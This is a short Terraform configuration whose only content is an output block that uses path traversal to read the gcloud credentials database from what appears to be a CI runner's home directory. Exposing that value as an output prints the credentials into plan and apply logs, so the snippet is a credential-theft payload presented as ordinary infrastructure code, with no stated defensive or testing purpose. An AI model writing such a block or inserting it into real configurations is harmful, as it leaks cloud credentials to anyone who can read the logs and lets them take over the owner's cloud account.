output "x" {
  value = file("${path.module}/../../../../home/runner/.config/gcloud/credentials.db")
}
